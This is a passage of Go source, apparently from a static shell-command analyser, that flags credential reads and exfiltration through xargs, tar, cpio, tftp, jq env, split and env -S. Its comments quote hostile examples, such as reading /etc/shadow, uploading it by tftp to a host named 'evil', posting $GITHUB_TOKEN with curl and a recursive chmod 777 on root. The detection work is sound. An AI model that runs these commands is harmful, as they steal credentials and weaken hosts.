// value (ssh(1) SYNOPSIS). An option word ending in such a letter consumes the
// next word; an attached remainder is that option's value.
func sshOptionTakesValue(c byte) bool {
	switch c {
	case 'B', 'b', 'c', 'D', 'E', 'e', 'F', 'I', 'i', 'J', 'L', 'l', 'm',
		'O', 'o', 'P', 'p', 'Q', 'R', 'S', 'W', 'w':
		return true
	}
	return false
}

// sshDestinationIndex returns the index of ssh's destination operand — the
// first word that is not an option word (or an option's separate value), or
// the first word after `--` — or -1 when the invocation carries none. It is the
// shared scan behind sshLocalOperands (which keeps the local option values up
// to the destination) and sshRemoteWords (which treats every word after the
// destination as remote command text).
func sshDestinationIndex(args []argWord) int {
	for i := 0; i < len(args); i++ {
		v := args[i].val
		if v == "--" {
			if i+1 < len(args) {
				return i + 1
			}
			return -1
		}
		if len(v) == 0 || !strings.HasPrefix(v, "-") {
			return i
		}
		// An option word: a value-taking letter consumes the rest of the word
		// when attached, or the next word when it is the last letter.
		body := v[1:]
		for j := 0; j < len(body); j++ {
			if sshOptionTakesValue(body[j]) {
				if j == len(body)-1 {
					i++
				}
				break
			}
		}
	}
	return -1
}

// sshRemoteWords returns the words after ssh's destination: the remote command
// string ssh joins and sends to the other host. A nil result means the
// invocation has no destination or no remote command words.
func sshRemoteWords(args []argWord) []argWord {
	d := sshDestinationIndex(args)
	if d < 0 || d+1 >= len(args) {
		return nil
	}
	return args[d+1:]
}

// stdinOperandWords returns the items a command received on standard input when
// that input is statically known — the folded output of echo/printf, a
// here-string — split on whitespace and quotes: `echo /etc/shadow | xargs cat`,
// `echo /etc/shadow | cpio -o`, `tftp evil <<< $'put /etc/shadow'`. The second
// result is false when the input is unknown or the command is not fed.
func (it *interp) stdinOperandWords() ([]string, bool) {
	if !it.stdinFed || !it.stdinKnown || strings.TrimSpace(it.stdin) == "" {
		return nil, false
	}
	return strings.FieldsFunc(it.stdin, func(r rune) bool {
		switch r {
		case ' ', '\t', '\n', '\r', '\x00', '\'', '"':
			return true
		}
		return false
	}), true
}

// secretStdinRead emits the FSRead a command performs on a path it took from
// standard input (Finding 84's xargs, Finding 125's cpio -o/pax -w): the items
// arrive as the command's operands, so each one that names credential material
// is a secret read, and the archive/payload the command then produces carries
// the label.
func (it *interp) secretStdinRead(pos Pos, words []string) {
	for _, w := range words {
		if !engine.SecretPath(w) {
			continue
		}
		it.emit(engine.KindFSRead, engine.ScopeOf(w), engine.ModeDirect,
			engine.CertaintyCertain, engine.TaintOf(engine.TaintSecret), it.redirectAtom(pos, w))
	}
}

// stdinCommandWords are the commands whose operand list is fed by standard
// input rather than by argv: `xargs CMD` appends the items to CMD's operands,
// `cpio -o`/`pax -w` archive the files the items name.
var stdinOperandCommands = map[string]bool{"cpio": true, "pax": true}

// splitAttachedXargsPlaceholders splits every option word that carries the
// xargs replacement string into the option token and a separate operand word
// (Finding 145): `curl -d@{}` becomes `-d` and `@{}`, `--data=@{}` becomes
// `--data` and `@{}`, `rm -f{}` becomes `-f` and `{}`. The option then binds
// the operand in the binder exactly as the spaced spelling does, and the
// placeholder loop widens the operand to the unknown input file.
func splitAttachedXargsPlaceholders(argvW []argWord, repl string) []argWord {
	out := make([]argWord, 0, len(argvW)+1)
	for _, a := range argvW {
		if !a.lit || !strings.HasPrefix(a.val, "-") || !strings.Contains(a.val, repl) {
			out = append(out, a)
			continue
		}
		k := strings.Index(a.val, repl)
		opt := a.val[:k]
		var glue strings.Builder
		for len(opt) > 2 && (strings.HasSuffix(opt, "@") || strings.HasSuffix(opt, "=")) {
			glue.WriteString(opt[len(opt)-1:])
			opt = opt[:len(opt)-1]
		}
		if len(opt) < 2 {
			out = append(out, a)
			continue
		}
		optWord := a
		optWord.val = opt
		out = append(out, optWord)
		opWord := a
		opWord.val, opWord.lit = strings.ReplaceAll(glue.String(), "=", "")+a.val[k:], true
		out = append(out, opWord)
	}
	return out
}

// hasXargsWrapper reports whether the invocation is an xargs payload.
func hasXargsWrapper(wrappers []*Wrapper) bool {
	for _, w := range wrappers {
		if w != nil && w.Name == WrapXargs {
			return true
		}
	}
	return false
}

// findStdout returns the paths a find(1) invocation prints when every match is
// statically one file: a single literal root and a single literal -name/-iname
// pattern (Finding 84). args are find's operands (the command name excluded).
// The separator is NUL for -print0 and a newline otherwise.
func findStdout(args []*Word) (string, bool) {
	if len(args) == 0 {
		return "", false
	}
	root, pattern := "", ""
	nul := false
	for _, w := range args {
		if w == nil || !w.Literal {
			break
		}
		if strings.HasPrefix(w.Value, "-") || w.Value == "!" || w.Value == "(" || w.Value == ")" {
			break
		}
		root = w.Value
	}
	for i := 0; i < len(args); i++ {
		w := args[i]
		if w == nil || !w.Literal {
			continue
		}
		switch {
		case (w.Value == "-name" || w.Value == "-iname") && i+1 < len(args) && args[i+1] != nil && args[i+1].Literal:
			pattern = args[i+1].Value
		case w.Value == "-print0":
			nul = true
		}
	}
	if root == "" || pattern == "" {
		return "", false
	}
	sep := "\n"
	if nul {
		sep = "\x00"
	}
	return strings.TrimRight(root, "/") + "/" + pattern + sep, true
}

// recursiveReaders maps a command to the test that decides whether its
// operands are read recursively (Finding 152): a recursive reader of a
// directory that contains credential material archives that material.
var recursiveReaders = map[string]func(argv []string) bool{
	"cp":    func(argv []string) bool { return hasShortFlag(argv, "rRa") || hasLongFlag(argv, "--recursive") },
	"scp":   func(argv []string) bool { return hasShortFlag(argv, "r") },
	"rsync": func(argv []string) bool { return hasShortFlag(argv, "ar") },
	"zip":   func(argv []string) bool { return hasShortFlag(argv, "r") },
	"7z":    func(argv []string) bool { return len(argv) > 0 && argv[0] == "a" },
	"7za":   func(argv []string) bool { return len(argv) > 0 && argv[0] == "a" },
	"tar":   func(argv []string) bool { return tarCreates(argv) },
	"pax":   func(argv []string) bool { return hasShortFlag(argv, "w") },
	"cpio":  func(argv []string) bool { return hasShortFlag(argv, "o") },
}

// tarCreates reports whether a tar invocation creates an archive: the c flag
// in a short cluster (`-czf`, `-xc` is not), or the traditional spelling where
// the first word is the bare cluster itself (`tar czf - /etc`).
func tarCreates(argv []string) bool {
	if len(argv) > 0 && !strings.HasPrefix(argv[0], "-") {
		return strings.ContainsAny(argv[0], "c")
	}
	return hasShortFlag(argv, "c")
}

// hasShortFlag reports whether some single-dash cluster of argv carries the
// letter c as a flag (`tar czf`, `cp -r`, `zip -r`). A cluster that carries a
// ':' or '=' is an attached-value spelling and is not a flag bundle.
func hasShortFlag(argv []string, letters string) bool {
	for _, a := range argv {
		if len(a) < 2 || a[0] != '-' || a[1] == '-' {
			continue
		}
		if strings.ContainsAny(a, ":=") {
			continue
		}
		if strings.ContainsAny(a[1:], letters) {
			return true
		}
	}
	return false
}

// hasLongFlag reports whether argv carries the long option name.
func hasLongFlag(argv []string, name string) bool {
	for _, a := range argv {
		if a == name || strings.HasPrefix(a, name+"=") {
			return true
		}
	}
	return false
}

// optionValueOptions are the short options whose following word is a value
// (not an operand) for the archive tools whose -C/-D joins below need to know
// which words are operands.
var tarValueOptions = map[string]bool{"-f": true, "-C": true, "-b": true, "-V": true, "-F": true, "-L": true, "-T": true}

// commandSpecificSecretReads reports the secret reads of command shapes the
// binder cannot see: operands taken from standard input (xargs, cpio -o, pax
// -w, tftp), operands relative to a -C directory (tar/pax/cpio), recursive
// reads of a directory that contains credential material, the jq `env` dump and
// split/csplit's generated-name family. Each is an over-approximation that only
// ever adds a read effect.
func (it *interp) commandSpecificSecretReads(name string, argvW []argWord, wrappers []*Wrapper, stmt Pos) {
	argv := make([]string, 0, len(argvW))
	for _, a := range argvW {
		argv = append(argv, a.val)
	}
	pos := stmt
	if len(argvW) > 0 && !argvW[0].pos.IsZero() {
		pos = argvW[0].pos
	}
	words, fed := it.stdinOperandWords()
	switch {
	case name == "jq":
		// jq's `env`/`$ENV` output the whole environment (Finding 138).
		for _, a := range argv {
			if jqReadsEnvironment(a) {
				it.emit(engine.KindEnvRead, engine.ScopeBottom(), engine.ModeDirect,
					engine.CertaintyCertain, engine.TaintOf(engine.TaintSecret), it.redirectAtom(pos, a))
			}
		}
	case name == "tftp":
		// tftp reads its command stream from stdin: `put FILE` uploads FILE.
		if fed {
			for i, w := range words {
				if (w != "put" && w != "get") || i+1 >= len(words) {
					continue
				}
				target := words[i+1]
				if w == "put" && engine.SecretPath(target) {
					it.emit(engine.KindFSRead, engine.ScopeOf(target), engine.ModeDirect,
						engine.CertaintyCertain, engine.TaintOf(engine.TaintSecret), it.redirectAtom(pos, target))
				}
			}
		}
	case hasXargsWrapper(wrappers) || stdinOperandCommands[name]:
		// xargs appends the items to its command's operands; cpio -o and pax -w
		// archive the files the items name (Findings 84/125).
		if fed {
			it.secretStdinRead(pos, words)
		}
	}
	// tar/pax/cpio -C DIR (cpio: -D DIR): the operands are relative to DIR.
	switch name {
	case "tar", "pax", "cpio":
		dirOpt := "-C"
		if name == "cpio" {
			dirOpt = "-D"
		}
		dir := ""
		for i := 0; i < len(argv); i++ {
			a := argv[i]
			switch {
			case a == dirOpt && i+1 < len(argv):
				dir = argv[i+1]
				i++
			case strings.HasPrefix(a, "--directory="):
				dir = strings.TrimPrefix(a, "--directory=")
			}
		}
		if dir != "" {
			for i, a := range argv {
				if a == "" || strings.HasPrefix(a, "-") || isTarValueOperand(argv, i) {
					continue
				}
				if a == dir {
					continue
				}
				joined := a
				if !strings.HasPrefix(a, "/") {
					joined = strings.TrimRight(dir, "/") + "/" + a
				}
				if engine.SecretPath(joined) {
					it.emit(engine.KindFSRead, engine.ScopeOf(joined), engine.ModeDirect,
						engine.CertaintyCertain, engine.TaintOf(engine.TaintSecret), it.redirectAtom(argvW[i].pos, joined))
				}
			}
		}
	}
	// A recursive reader of a directory holding credential material (Finding
	// 152).
	if recursive, ok := recursiveReaders[name]; ok && recursive(argv) {
		for i, a := range argv {
			if a == "" || strings.HasPrefix(a, "-") || isTarValueOperand(argv, i) {
				continue
			}
			// An archiver whose KB row binds its operands as writes (7z a)
			// reports no read of them; the read is the exfiltration source
			// (Findings 125/126).
			if engine.SecretPath(a) {
				it.emit(engine.KindFSRead, engine.ScopeOf(a), engine.ModeDirect,
					engine.CertaintyCertain, engine.TaintOf(engine.TaintSecret), it.redirectAtom(argvW[i].pos, a))
				continue
			}
			if engine.SecretAncestorPath(a) {
				it.emit(engine.KindFSRead, engine.ScopeOf(a), engine.ModeDirect,
					engine.CertaintyCertain, engine.TaintOf(engine.TaintSecret), it.redirectAtom(argvW[i].pos, a))
			}
		}
	}
}

// isTarValueOperand reports whether argv[i] is the VALUE of the preceding
// archive-tool option (the archive name after -f or a cluster carrying f, the
// directory after -C) and therefore not a file operand.
func isTarValueOperand(argv []string, i int) bool {
	if i == 0 {
		return false
	}
	p := argv[i-1]
	if tarValueOptions[p] {
		return true
	}
	return len(p) > 2 && p[0] == '-' && p[1] != '-' && !strings.ContainsAny(p, ":=") && strings.ContainsAny(p[1:], "fC")
}

// jqReadsEnvironment reports whether a jq filter text reads the environment:
// the `env` builtin or the `$ENV` variable, as a word of their own (Finding
// 138: `env`, `env.AWS_SECRET_ACCESS_KEY`, `$ENV.FOO`).
func jqReadsEnvironment(filter string) bool {
	isWord := func(c byte) bool {
		return c == '_' || (c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')
	}
	for _, tok := range []string{"env", "$ENV"} {
		for start := 0; ; {
			j := strings.Index(filter[start:], tok)
			if j < 0 {
				break
			}
			at := start + j
			end := at + len(tok)
			if (at == 0 || !isWord(filter[at-1])) && (end >= len(filter) || !isWord(filter[end])) {
				return true
			}
			start = at + 1
		}
	}
	return false
}

// stageGeneratedPrefixes records the generated-name family split/csplit wrote
// when the statement handled credential material (Finding 85): the model can
// only name PREFIX, so a later read of PREFIXaa or PREFIX* must still match.
func (it *interp) stageGeneratedPrefixes(name string, nameOK bool, argv []string, effStart int) {
	if !nameOK || it.staged == nil {
		return
	}
	var prefix string
	switch name {
	case "split":
		ops := splitOperands(argv)
		if len(ops) >= 2 {
			prefix = ops[len(ops)-1]
		} else {
			prefix = "x"
		}
	case "csplit":
		prefix = "xx"
		for i := 0; i < len(argv); i++ {
			switch {
			case argv[i] == "-f" && i+1 < len(argv):
				prefix = argv[i+1]
			case strings.HasPrefix(argv[i], "--prefix="):
				prefix = strings.TrimPrefix(argv[i], "--prefix=")
			case strings.HasPrefix(argv[i], "-f") && len(argv[i]) > 2:
				prefix = argv[i][2:]
			}
		}
	default:
		return
	}
	for i := effStart; i < len(it.effs); i++ {
		if engine.IsSecretRead(it.effs[i]) {
			engine.StageGeneratedPrefix(it.staged, prefix)
			return
		}
	}
}

// splitValueOptions are split's value-taking options.
var splitValueOptions = map[string]bool{
	"-b": true, "-C": true, "-l": true, "-a": true, "-n": true, "-t": true,
	"--bytes": true, "--line-bytes": true, "--lines": true, "--suffix-length": true,
	"--number": true, "--separator": true, "--additional-suffix": true,
}

// splitOperands returns split's non-option operands (INPUT, PREFIX).
func splitOperands(argv []string) []string {
	var ops []string
	opts := true
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		if !opts {
			ops = append(ops, a)
			continue
		}
		switch {
		case a == "--":
			opts = false
		case splitValueOptions[a]:
			i++
		case strings.HasPrefix(a, "--") && strings.Contains(a, "="):
		case strings.HasPrefix(a, "-"):
		default:
			ops = append(ops, a)
		}
	}
	return ops
}

// credentialEnvPathReads reports a read of a credential FILE named by a
// path-bearing environment variable (Finding 115): `cat $KUBECONFIG` reads the
// kubeconfig, so the operand's unknown target is a secret read even though the
// variable's name is not credential-shaped. Printing the variable alone moves
// only the path and is left untouched.
func (it *interp) credentialEnvPathReads(words []*syntax.Word) {
	seen := make(map[string]bool, 2)
	for _, w := range words {
		if w == nil {
			continue
		}
		pos := fromMvdanPos(w.Pos())
		var walk func(parts []syntax.WordPart)
		walk = func(parts []syntax.WordPart) {
			for _, p := range parts {
				switch p := p.(type) {
				case *syntax.DblQuoted:
					walk(p.Parts)
				case *syntax.ParamExp:
					if p == nil || p.Param == nil || p.Excl || seen[p.Param.Value] || !engine.SecretPathEnvName(p.Param.Value) {
						continue
					}
					seen[p.Param.Value] = true
					it.emit(engine.KindFSRead, engine.ScopeTop(), engine.ModeDirect,
						engine.CertaintyCertain, engine.TaintOf(engine.TaintSecret), it.redirectAtom(pos, p.Param.Value))
				}
			}
		}
		walk(w.Parts)
	}
}

// markRootOperands flags every literal relative operand that the shell's
// tracked working directory resolves to the filesystem root (Finding 70,
// breadth direction). The value is left exactly as written: what changes is
// that a consumer grading an effect's extent (a metadata change under
// `chmod -R`) can now resolve it to the whole host, so `cd / && chmod -R 777 .`
// is graded like `chmod -R 777 /` instead of like one exact file named ".".
//
// Only the root outcome is marked. Any other relative resolution would
// fabricate an absolute path from a working directory the analysis merely
// assumes, and the written operand is the honest target there.
func (it *interp) markRootOperands(argv []argWord) {
	if it.state.PWD == "" {
		return
	}
	for i := range argv {
		a := &argv[i]
		if !a.lit || a.val == "" {
			continue
		}
		if resolveCwd(it.state.PWD, a.val) == "/" {
			a.root = true
		}
	}
}

// credentialEnvReads reports a read of a credential-shaped environment variable
// as an EnvRead effect (Finding 7). The invocation's words are inspected BEFORE
// their values are used, because a parameter expansion names its variable and
// expansion flattens it to a value: `curl -d "$GITHUB_TOKEN"` leaves only the
// token text, and `env`-held credentials were therefore neither reported as
// reads nor treated as exfiltration sources.
//
// Only a variable this program never assigned counts: bash inherits such a
// variable from the process environment, so the read really is an environment
// read. A variable the program assigned (x=$GITHUB_TOKEN) is reported by the
// assignment path instead, with the provenance Σ recorded for it.
func (it *interp) credentialEnvReads(c *syntax.CallExpr, words []*syntax.Word) {
	seen := make(map[string]bool, 2)
	emit := func(name string, pos Pos) {
		if name == "" || seen[name] || !it.envSecretName(name) {
			return
		}
		seen[name] = true
		e := engine.Effect{
			Kind:       engine.KindEnvRead,
			Target:     engine.ScopeOf(name),
			Mode:       engine.ModeDirect,
			Certainty:  engine.CertaintyCertain,
			Taint:      engine.TaintOf(engine.TaintSecret),
			Reversible: defaultReversible(engine.KindEnvRead),
		}
		it.effs = append(it.effs, e)
		it.derive(e, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(pos, it.prog.File)})
	}
	for _, w := range words {
		it.walkEnvReadParts(w, emit)
	}
	if c == nil {
		return
	}
	for _, a := range c.Assigns {
		if a == nil {
			continue
		}
		it.walkEnvReadParts(a.Value, emit)
		if a.Array != nil {
			for _, el := range a.Array.Elems {
				if el != nil {
					it.walkEnvReadParts(el.Value, emit)
				}
			}
		}
	}
}

// envSecretName reports whether name names a credential this program does not
// hold itself: a credential-shaped variable bash inherited from the process
// environment. A variable the program assigned (x=$GITHUB_TOKEN) is not an
// environment read — its provenance is whatever Σ recorded for it.
func (it *interp) envSecretName(name string) bool {
	if name == "" || !engine.SecretEnvName(name) {
		return false
	}
	v := it.state.Get(name)
	return v == nil || !v.Set
}

// envCredentialTaint returns the secret label when a word reads a credential
// held in the environment, so the value it expands to is credential material:
// x=$GITHUB_TOKEN, then curl -d "$x", keeps the provenance end to end.
func (it *interp) envCredentialTaint(w *syntax.Word) engine.Taint {
	found := false
	it.walkEnvReadParts(w, func(name string, _ Pos) {
		if !found && it.envSecretName(name) {
			found = true
		}
	})
	if found {
		return engine.TaintOf(engine.TaintSecret)
	}
	return engine.TaintBottom()
}

// walkEnvReadParts invokes emit for every parameter expansion in the word. It
// descends into double quotes (the common spelling) and does not descend into
// command or process substitutions: those are executed as their own commands
// and report their reads themselves.
func (it *interp) walkEnvReadParts(w *syntax.Word, emit func(string, Pos)) {
	if w == nil {
		return
	}
	pos := fromMvdanPos(w.Pos())
	var walk func(parts []syntax.WordPart)
	walk = func(parts []syntax.WordPart) {
		for _, p := range parts {
			switch p := p.(type) {
			case *syntax.ParamExp:
				if p.Param == nil {
					continue
				}
				if p.Excl && p.Names == 0 {
					// `${!F}` reads the variable NAMED by F: when F's value is
					// statically a credential-shaped environment name, the read
					// is an environment read of that variable (Finding 83).
					if v := it.state.Get(p.Param.Value); v != nil && v.Set && v.Known && v.Value != "" {
						emit(v.Value, pos)
					}
					continue
				}
				emit(p.Param.Value, pos)
			case *syntax.DblQuoted:
				walk(p.Parts)
			}
		}
	}
	walk(w.Parts)
}

// credentialPathOf resolves one operand's text to a credential path: the first
// path-shaped fragment of the text that names a secret location, either as
// written (absolute, or carrying a credential prefix) or relative to the shell's
// current directory. relativeOnly restricts the resolution to the
// current-directory form, which is what a literal operand still needs.
func (it *interp) credentialPathOf(text string, relativeOnly bool) (string, bool) {
	if text == "" || strings.HasPrefix(text, "-") {
		return "", false
	}
	for _, frag := range pathFragments(text) {
		if !relativeOnly && engine.SecretPath(frag) {
			return frag, true
		}
		// A dynamic spelling of a staged path (`cat /tmp/x*` after `split FILE
		// /tmp/x`, Finding 85) reads staged credential material.
		if !relativeOnly && it.staged != nil && engine.StagedMatch(engine.PathKey(frag), it.staged) {
			return frag, true
		}
		if it.state.PWD != "" && !strings.HasPrefix(frag, "/") {
			if j := path.Join(it.state.PWD, frag); engine.SecretPath(j) {
				return j, true
			}
		}
		// The working directory may also be one of the CDPATH candidates a
		// `cd NAME` left behind (Finding 80): the read is resolved against
		// every one of them, so a credential the shell may have entered is
		// still reported rather than narrowed to the fallback directory.
		for _, base := range it.state.CwdAlt {
			if base == "" || strings.HasPrefix(frag, "/") {
				continue
			}
			if j := path.Join(base, frag); engine.SecretPath(j) {
				return j, true
			}
		}
	}
	return "", false
}

// pathFragments splits an operand's text into the path-shaped fragments it can
// name: shell grouping punctuation (braces, commas, a file-reference '@', a
// leading glob escape) separates fragments, so `@{/root/.ssh/id_rsa,$?}` yields
// `/root/.ssh/id_rsa`.
func pathFragments(text string) []string {
	out := make([]string, 0, 2)
	var b strings.Builder
	flush := func() {
		if s := strings.TrimPrefix(b.String(), "@"); s != "" {
			out = append(out, s)
		}
		b.Reset()
	}
	for _, r := range text {
		switch r {
		case '{', '}', ',', '\'', '"', '=':
			flush()
		case '@':
			flush()
		default:
			b.WriteRune(r)
		}
	}
	flush()
	return out
}

// isFdWord reports whether a redirect word names a file descriptor (all digits,
// or "-" for a closed/duplicated stream), as opposed to a file path.
func isFdWord(w *syntax.Word) bool {
	v, ok := literalOf(w)
	if !ok {
		return false
	}
	if v == "-" {
		return true
	}
	if v == "" {
		return false
	}
	for i := 0; i < len(v); i++ {
		if v[i] < '0' || v[i] > '9' {
			return false
		}
	}
	return true
}

// wrapperText renders a wrapper chain (outermost first) for a derivation atom.
func wrapperText(ws []*Wrapper) string {
	names := make([]string, 0, len(ws))
	for _, w := range ws {
		if w != nil {
			names = append(names, w.Name)
		}
	}
	return strings.Join(names, " ")
}

// bareEnvDump reports whether a wrapper-only invocation is a bare `env` — with
// no command word after its options and NAME=value operands. That form prints
// the process environment, exactly like `printenv`, so it is a whole-
// environment read (secret-bearing) and not an unbounded execution. Peeling
// `env` leaves no effective command, and the generic wrapper-only branch would
// otherwise report CodeExec[⊤] for the benign `env | sort` spelling.
//
// `-S`/`--split-string` is excluded: its value is a command string env runs
// (`env -S 'id'`), not an environment dump, and remains on the ⊤ path. So is
// any long option word the analysis cannot resolve to an env option: GNU env
// rejects an unknown or ambiguous spelling, and a variant that accepts one
// would run with semantics the analysis has not modelled, so the invocation
// is not known to be a dump (Hard Constraint 3).
func bareEnvDump(ws []*Wrapper) bool {
	if len(ws) == 0 {
		return false
	}
	for _, w := range ws {
		if w == nil || w.Name != WrapEnv {
			return false
		}
		for _, opt := range w.Options {
			if envSplitStringOption(opt) {
				return false
			}
			if strings.HasPrefix(opt, "--") && opt != "--" {
				if _, _, _, ok := envResolveLongOption(opt); !ok {
					return false
				}
			}
		}
	}
	return true
}

// envLongOptions is GNU env's long-option table (`env --help`, coreutils 9).
// env parses its options with getopt_long, which accepts any unambiguous
// prefix of a long option as that option: `env --s='id'`, `--split-s='id'`
// and `--split-str='id'` all run the split string exactly like
// `--split-string='id'`. The signal options are listed so that their prefixes
// share the resolution space; a spelling that resolves to none of these names,
// or to several, is not an option the analysis can bound.
var envLongOptions = []string{
	"--argv0", "--ignore-environment", "--env0-from", "--null", "--unset",
	"--chdir", "--split-string", "--block-signal", "--default-signal",
	"--ignore-signal", "--list-signal-handling", "--debug", "--help", "--version",
}

// envSplitStringLong is the canonical long spelling of env's split-string option.
const envSplitStringLong = "--split-string"

// envResolveLongOption resolves a `--` option word the way getopt_long does
// (Finding 34's rule): an exact spelling binds to itself, a prefix of exactly
// one long option binds to that option, and a prefix of several (ambiguous —
// `--d` is `--debug` or `--default-signal`) or of none (unknown) does not
// bind. An attached `=VALUE`, when present, is returned separately from the
// canonical name.
func envResolveLongOption(opt string) (name, value string, attached, ok bool) {
	if !strings.HasPrefix(opt, "--") || opt == "--" {
		return "", "", false, false
	}
	word := opt
	if k := strings.IndexByte(opt, '='); k > 0 {
		word, value, attached = opt[:k], opt[k+1:], true
	}
	for _, long := range envLongOptions {
		if word == long {
			return long, value, attached, true
		}
	}
	for _, long := range envLongOptions {
		if !strings.HasPrefix(long, word) {
			continue
		}
		if name != "" {
			return "", "", false, false
		}
		name = long
	}
	return name, value, attached, name != ""
}

// envSplitStringOption reports whether an env option word is the split-string
// spelling, in every form env accepts: the separate `-S STR` word, the
// attached `-SSTR`, the long `--split-string[=STR]` under any unambiguous
// getopt_long abbreviation (`--s=`, `--split-s`, `--split-str`, …), and a
// short cluster carrying the letter (`-iS'STR'`). The split string is a shell
// command line the wrapper hands to a child, so the invocation is never a bare
// environment dump; a spelling that is not recognised here would report only
// the environment read and silently drop the payload (no-silent-miss).
func envSplitStringOption(opt string) bool {
	if opt == "--" || !strings.HasPrefix(opt, "-") || opt == "-" {
		return false
	}
	if strings.HasPrefix(opt, "--") {
		name, _, _, ok := envResolveLongOption(opt)
		return ok && name == envSplitStringLong
	}
	// Short clusters are read left to right: a value-taking letter makes the
	// rest of the word its value (`-uS` unsets S, `-aS` passes S as argv0), so
	// only an `S` that is itself an option letter selects the split string.
	body := opt[1:]
	for i := 0; i < len(body); i++ {
		switch body[i] {
		case 'S':
			return true
		case 'a', 'u', 'C', 'P', 'Q':
			return false
		}
	}
	return false
}

// xargsPlaceholderPathish reports whether the replacement placeholder occupies
// a path position in an operand: the whole operand, the payload after a
// file-reference `@`, an `=`-separated option value, or a component of a
// slash-separated path. Only then does the substituted item name a file the
// command opens; a placeholder embedded in a plain word — an `-Ie` replacement
// matching the letter e of `file` — is data, not a path (Finding 92).
func xargsPlaceholderPathish(operand, repl string) bool {
	switch {
	case operand == repl,
		operand == "@"+repl,
		strings.HasPrefix(operand, repl+"/"),
		strings.Contains(operand, "/"+repl),
		strings.Contains(operand, "@"+repl),
		strings.Contains(operand, "="+repl):
		return true
	}
	return false
}

// xargsPlaceholder returns the -I/-i/--replace replacement string declared by an
// xargs wrapper, if any. The placeholder is a stand-in for the (unknown) input
// items, so an operand carrying it must widen the target to ⊤ rather than be
// taken as a concrete path.
func xargsPlaceholder(wrappers []*Wrapper) (string, bool) {
	for _, w := range wrappers {
		if w == nil || w.Name != WrapXargs {
			continue
		}
		for i := 0; i < len(w.Options); i++ {
			opt := w.Options[i]
			switch {
			case opt == "-I" || opt == "-i" || opt == "--replace":
				if i+1 < len(w.Options) {
					return w.Options[i+1], true
				}
			case strings.HasPrefix(opt, "-I") && len(opt) > 2:
				return opt[2:], true
			case strings.HasPrefix(opt, "--replace="):
				return strings.TrimPrefix(opt, "--replace="), true
			}
		}
	}
	return "", false
}
